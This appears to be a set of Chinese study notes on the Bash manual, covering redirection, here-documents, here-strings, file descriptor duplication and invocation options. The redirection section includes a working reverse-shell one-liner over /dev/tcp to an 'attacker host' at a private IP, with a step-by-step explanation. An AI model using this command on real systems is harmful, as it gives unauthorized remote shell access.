[gun 官网文档](https://www.gnu.org/software/bash/manual/html_node/index.html)

- [索引](https://www.gnu.org/software/bash/manual/html_node/Indexes.html)

社区教程
- https://bash.cyberciti.biz/guide/Main_Page

## 3. 基本 Shell 特性

### 3.6 重定向

https://www.gnu.org/software/bash/manual/html_node/Redirections.html

在命令执行之前，可以使用由 shell 解释的特殊记法对其输入和输出进行重定向。
> 重定向为 bash 语法

```sh
# 复合命令，无效语句
<<END while read LINE; do echo "$LINE"; sleep 0.1; done 
END

# 复合命令，有效语句
while read LINE; do echo "$LINE"; sleep 0.1; done <<END
END
```

> `exec {d}</` 重定向根目录，将自动分配的 fd 保存到变量 `$d`

在以下描述中，如果省略文件描述符编号，并且重定向运算符的第一个字符是 `<`，则该重定向指标准输入（文件描述符 0）。如果重定向运算符的第一个字符是 `>`，则该重定向指标准输出（文件描述符 1）。
> 默认重定向描述符出处

当在重定向中使用时，Bash 会特殊处理几个文件名，如下表所述。如果运行 Bash 的操作系统提供这些特殊文件，Bash 会使用它们；否则 Bash 会在内部模拟它们，行为如下所述。
> 操作系统或提供，但不提供时 bash 尝试模拟
> 作为“可选功能”，从而可被关闭。不一定启用，见“10.8 可选特性”小节

- `/dev/fd/fd`  
  如果 `fd` 是有效整数，则复制文件描述符 `fd`。

- `/dev/stdin`  
  复制文件描述符 0。

- `/dev/stdout`  
  复制文件描述符 1。

- `/dev/stderr`  
  复制文件描述符 2。

- `/dev/tcp/host/port` 🥷  
  如果 `host` 是有效主机名或 Internet 地址，且 `port` 是整数端口号或服务名，Bash 会尝试打开相应的 TCP 套接字。
  > 无网络工具带外

- `/dev/udp/host/port`  
  如果 `host` 是有效主机名或 Internet 地址，且 `port` 是整数端口号或服务名，Bash 会尝试打开相应的 UDP 套接字。


反向 shell

```sh
exec 196<>/dev/tcp/192.168.38.133/1331; sh <&196 >&196 2>&196
```
1. 打开到攻击者主机 `192.168.38.133:1331` 的 tcp 连接
2. 重定向 tcp 连接的读写 fd 到 fd 196
3. 将 shell 的 stdin/stdout/stderr 重定向到此 tcp 连接

#### 3.6.1 重定向输入

重定向输入会打开名称由 `word` 扩展结果得到的文件，用于在文件描述符 `n` 上读取；如果未指定 `n`，则在标准输入（文件描述符 0）上读取。
> 即
> - `命令 < 文件` 命令读取文件内容
> - `< 文件 命令` 标准输入读取文件内容后，传递到命令

#### 3.6.2 重定向输出

重定向输出会打开名称由 `word` 扩展结果得到的文件，用于在文件描述符 `n` 上写入；如果未指定 `n`，则在标准输出（文件描述符 1）上写入。如果文件不存在，则创建它；如果文件已存在，则将其截断为零长度。

重定向输出的一般格式为：

```bash
[n]>[|]word
```

- 如果重定向运算符是 `>`，并且 `set` 内建命令的 `noclobber` 选项已启用，那么当 `word` 扩展结果所命名的文件存在且是常规文件时，重定向失败。

- 如果重定向运算符是 `>|`，或者重定向运算符是 `>` 且 `set` 内建命令的 `noclobber` 选项未启用，则即使 `word` 命名的文件存在，Bash 也会尝试重定向。
    > 即，此时 `>` 将重定向的数据覆盖写入文件。如果指定的文件不存在，则创建。  
    > - 权限为 `rw-rw-rw-` (`0666`)

```sh
if ! 命令 >/dev/null 2>&1; then
```
- 将命令的标准输出重定向到黑洞丢弃，将标准错误重定向到标准输出（当前为黑洞丢弃）
- 使用命令的返回状态码进行判断


#### 3.6.6 Here 文档 —— 使用定界符标记的无引号字符串

这种类型的重定向指示 shell 从当前源读取输入，直到读取到仅包含 `delimiter` 的一行（没有尾随空白）。在此之前的全部行随后成为某个命令的标准输入（如果指定了 `n`，则为文件描述符 `n`）。

Here 文档的格式为：

```bash
[n]<<[-]word
        here-document
delimiter
```

```sh
命令 << 自定义结束符
	文档内容
自定义结束符
```

示例

```sh
cat <<END | while read LINE; do echo "$LINE"; sleep 0.1; done
END

while read LINE; do echo "$LINE"; sleep 0.1; done <<END
END
```

#### 3.6.7 Here 字符串

Here 文档的一种变体，格式为：

```bash
[n]<<< word
```

```sh
# 末尾包含换行符
命令 <<< '字符串'
``` 

#### 3.6.8 复制文件描述符

重定向运算符

```bash
[n]<&word
```

用于复制输入文件描述符。如果未指定 `n`，则使用标准输入（文件描述符 0）。

运算符

```bash
[n]>&word
```

类似地用于复制输出文件描述符。如果未指定 `n`，则使用标准输出（文件描述符 1）。

```sh
# fd2 复制 fd1 的输出文件描述符，此时 fd2 与 fd1 指向相同文件
2>&1
```

#### 3.6.10 打开用于读写的文件描述符

重定向运算符

```bash
[n]<>word
```

打开名称由 `word` 扩展结果得到的文件，用于在文件描述符 `n` 上读写；如果未指定 `n`，则在文件描述符 0 上读写。如果文件不存在，则创建它。（`n` 得到 `word` 的读写文件描述符）

## 4. Shell 内建命令

### 4.2 Bash 内建命令

## 6. bash 功能

### 6.1 调用 Bash

https://www.gnu.org/software/bash/manual/html_node/Special-Parameters.html

```sh
bash [long-opt] [-ir] [-abefhkmnptuvxdBCDHP] [-o option]
    [-O shopt_option] [argument ...]
bash [long-opt] [-abefhkmnptuvxdBCDHP] [-o option]
    [-O shopt_option] -c string [argument ...]
bash [long-opt] -s [-abefhkmnptuvxdBCDHP] [-o option]
    [-O shopt_option] [argument ...]
```

还有一些单字符选项可以在调用时提供，但 `set` 内建命令不支持这些选项。

- `-c`  
    从第一个非选项参数 `command_string` 读取并执行命令，然后退出。如果 `command_string` 之后还有参数，则第一个参数赋值给 `$0`，其余参数赋值给位置参数。对 `$0` 的赋值设置 shell 的名称，该名称用于警告和错误消息。

- `-i`  
    强制 shell 以交互方式运行。交互式 shell 在“交互式 Shell”中描述。

- `-r`  
    使 shell 成为受限 shell（参见“受限 Shell”）。

- `-s`  
    如果存在此选项，或者在选项处理之后没有剩余参数，则 Bash 从标准输入读取命令。此选项允许在调用交互式 shell 时或通过管道读取输入时设置位置参数。
    > 将残留设置为参数，并不尝试执行

## 10. 安装 Bash

### 10.8 可选特性

Bash 的 `configure` 有许多 `--enable-feature` 选项，其中 `feature` 表示 Bash 的可选部分。还有若干 `--with-package` 选项，其中 `package` 类似于 `bash-malloc` 或 `afs`。要关闭默认使用的某个包，请使用 `--without-package`。要配置 Bash 不启用默认启用的某项特性，请使用 `--disable-feature`。

以下是 Bash `configure` 可识别的 `--enable-` 和 `--with-` 选项的列表。

- `--enable-dev-fd-stat-broken`  
    如果对 `/dev/fd/N` 调用 `stat` 返回的结果与对文件描述符 `N` 调用 `fstat` 返回的结果不同，请提供此选项以启用变通方案。这会影响测试文件属性的条件命令。

- `--enable-net-redirections`  
    这会启用重定向中使用 `/dev/tcp/host/port` 和 `/dev/udp/host/port` 形式文件名时的特殊处理（参见“重定向”）。
    > bash 重定向设备作为可选功能，而可被关闭